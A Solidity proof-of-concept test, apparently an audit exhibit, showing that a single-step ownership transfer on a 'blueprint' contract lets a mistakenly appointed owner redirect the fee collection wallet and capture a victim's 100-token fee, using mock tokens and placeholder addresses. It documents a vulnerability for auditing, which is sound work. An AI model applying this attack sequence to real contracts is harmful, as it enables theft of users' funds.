// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9108_L07b1b2b3_r4 is ExhibitHarness {
    address constant ATTACKER = address(0xBEEF);
    address constant VICTIM = address(0xCAFE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_victim_mistake", 1);

        _attacker(ATTACKER);
        _victim(VICTIM);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupPayment();
        _fundVictim();

        // Owner mistakenly transfers ownership to attacker (single-step, no acceptance).
        blueprint.transferOwnership(ATTACKER);

        // Attacker, now owner, redirects the fee collection wallet to itself.
        vm.prank(ATTACKER);
        blueprint.setFeeCollectionWalletAddress(ATTACKER);

        // Victim performs a normal paid agent creation; fee now flows to attacker.
        vm.prank(VICTIM);
        blueprint.createAgentWithToken(
            bytes32(uint256(1)), "proposal", address(0), "https://server", address(mockToken)
        );

        assertEq(mockToken.balanceOf(ATTACKER), 100e18, "attacker did not capture protocol fee");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _fundVictim() private {
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }
}
